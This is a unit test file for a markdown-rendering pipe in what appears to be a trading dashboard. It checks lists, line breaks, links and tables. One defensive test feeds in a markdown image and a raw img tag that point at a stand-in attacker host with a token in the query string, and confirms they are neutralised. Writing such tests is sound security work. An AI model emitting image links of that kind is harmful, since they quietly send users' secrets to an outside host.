import { MarkdownPipe } from './markdown.pipe';

describe('MarkdownPipe', () => {
  const md = (text: string) => new MarkdownPipe().transform(text);

  it('renders bold and lists', () => {
    expect(md('- **marketd**: down\n- **trader**: up')).toBe(
      '<ul>\n<li><strong>marketd</strong>: down</li>\n<li><strong>trader</strong>: up</li>\n</ul>\n',
    );
  });

  it('keeps single line breaks, so plain-text answers keep their lines', () => {
    expect(md('Yes, the feed is up.\nLast tick 2 s ago.')).toBe(
      '<p>Yes, the feed is up.<br>Last tick 2 s ago.</p>\n',
    );
  });

  it('leaves underscores inside a word alone', () => {
    expect(md('NIFTY_50_INDEX is up')).toBe('<p>NIFTY_50_INDEX is up</p>\n');
  });

  it('never loads anything: images become their alt text, raw HTML becomes text', () => {
    expect(md('![secret](https://evil.example/?d=token)')).toBe('<p>secret</p>\n');
    expect(md('<img src="https://evil.example/x">')).not.toContain('<img');
  });

  it('opens links in a new tab', () => {
    expect(md('[Kite](https://kite.trade)')).toBe(
      '<p><a href="https://kite.trade" target="_blank" rel="noopener noreferrer">Kite</a></p>\n',
    );
  });

  it('shows task-list boxes as characters', () => {
    expect(md('- [x] marketd\n- [ ] engine')).toContain('☑ marketd');
  });

  it('renders tables', () => {
    expect(md('| day | close |\n| --- | --- |\n| Mon | 24100 |')).toContain('<td>24100</td>');
  });
});
